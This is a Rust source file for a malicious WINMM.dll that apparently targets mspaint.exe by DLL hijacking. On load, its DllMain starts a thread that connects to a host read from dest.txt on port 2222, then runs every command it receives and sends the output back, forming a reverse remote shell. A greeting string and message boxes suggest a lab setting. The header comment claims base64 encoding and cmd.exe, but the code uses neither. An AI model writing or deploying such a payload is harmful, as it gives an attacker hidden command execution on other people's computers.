// shim.rs — clean Rust port of shim.cpp
// WINMM.dll payload for ocbridge: connects to the phone, receives base64
// commands, executes them via cmd.exe, returns base64-encoded output.

#![allow(non_snake_case)]
#![cfg(windows)]
use shlex;
use std::cell::{Cell, RefCell};
use std::ffi::c_void;
use std::io::{Read, Write};
use std::mem::MaybeUninit;
use std::net::{TcpStream, ToSocketAddrs};
use std::process::{Command, exit};
use std::sync::{Arc, LazyLock, Mutex, RwLock};
use std::time::Duration;
use std::{fs, thread};

use windows_sys::Win32::Foundation::HINSTANCE;
use windows_sys::Win32::System::LibraryLoader::DisableThreadLibraryCalls;
use windows_sys::Win32::System::SystemServices::DLL_PROCESS_ATTACH;

const MARK: &str = "CAND:mspaint_winmm:";

static STREAM: LazyLock<RwLock<Option<TcpStream>>> = LazyLock::new(|| RwLock::default());

// --- Helpers ---

fn send_all(stream: &mut TcpStream, data: &[u8]) -> bool {
    let mut sent = 0;
    while sent < data.len() {
        match stream.write(&data[sent..]) {
            Ok(n) if n > 0 => sent += n,
            _ => return false,
        }
    }
    true
}

fn read_file(path: &str) -> Option<String> {
    fs::read_to_string(path).ok()
}

fn get_gateway() -> Option<String> {
    // On Windows, use route table. Simplified: return None, caller handles.
    None
}

fn run_and_reply_command(cmd: String) -> String {
    let tmp_dir = ".\\tmp";
    let _ = fs::create_dir_all(tmp_dir);

    let Some(lex) = shlex::split(&cmd) else {
        return format!("{}ERROR: {}", MARK, "invalid command");
    };

    let Some((bin, args)) = lex.split_first() else {
        return format!("{}ERROR: {}", MARK, "invalid command");
    };

    let output = Command::new(bin).args(args).output();

    let reply = match output {
        Ok(o) => {
            let mut result = String::from(MARK);
            result.push_str(&String::from_utf8_lossy(&o.stdout));
            result.push_str("\n--stderr--\n");
            result.push_str(&String::from_utf8_lossy(&o.stderr));
            result
        }
        Err(e) => format!("{}ERROR: {}", MARK, e),
    };

    reply
}

fn run_and_reply_command_stream(cmd: String) -> bool {
    let reply = run_and_reply_command(cmd);
    let _ = win_msgbox::information::<win_msgbox::Okay>(&reply.to_string()).show();
    return send_all(
        &mut STREAM.write().unwrap().as_mut().unwrap(),
        &reply.into_bytes(),
    );
}

fn bridge_session() {
    // Read destination
    let dest = {
        let contents = read_file("dest.txt");
        contents
            .map(|s| s.trim().to_string())
            .or_else(get_gateway)
            .unwrap_or_else(|| "127.0.0.1".to_string())
    };

    println!("CONNECTING TO ADDRESS: {}", dest);

    // Resolve address (handles IP literals, DNS, LLMNR)
    let addr_str = format!("{}:2222", dest);
    let socket_addr = match addr_str.to_socket_addrs() {
        Ok(mut addrs) => match addrs.next() {
            Some(a) => a,
            None => {
                eprintln!("No address resolved");
                return;
            }
        },
        Err(e) => {
            eprintln!("Resolve failed: {}", e);
            return;
        }
    };

    {
        let mut stream = match TcpStream::connect(socket_addr) {
            Ok(s) => s,
            Err(e) => {
                eprintln!("Connect failed: {}", e);
                return;
            }
        };
        // Greet
        if !send_all(&mut stream, b"ocbridge-lab-2026\n") {
            return;
        }
        *STREAM.write().unwrap() = Some(stream);
    }

    // Serve commands
    let mut cmd_buf = vec![0u8; 0x1000000];
    loop {
        // stream.read blocks until a new request is ready.
        let size = match STREAM.read().unwrap().as_ref().unwrap().read(&mut cmd_buf) {
            Ok(0) => continue,
            Ok(n) => n,
            Err(e) => {
                let _ = win_msgbox::information::<win_msgbox::Okay>(&e.to_string()).show();
                return;
            }
        };

        let cmd_str = {
            let lossy = String::from_utf8_lossy(&cmd_buf[..size]).into_owned();
            lossy.trim_end_matches(['\r', '\n']).to_string()
        };

        run_and_reply_command_stream(cmd_str);
        //thread::spawn(|| run_and_reply_command_stream(cmd_str));
    }
}

#[unsafe(no_mangle)]
pub extern "system" fn DllMain(inst: HINSTANCE, reason: u32, _reserved: *mut c_void) -> i32 {
    if reason != DLL_PROCESS_ATTACH {
        return 1;
    };
    unsafe {
        DisableThreadLibraryCalls(inst);
    };
    thread::spawn(|| {
        loop {
            bridge_session();
            let _ = win_msgbox::information::<win_msgbox::Okay>("I will reconnect!").show();
        }
    });
    return 1;
}

// `mspaint.exe` will crash unless this shim method is attached with the DLL.
#[unsafe(no_mangle)]
pub extern "system" fn timeGetTime() {}
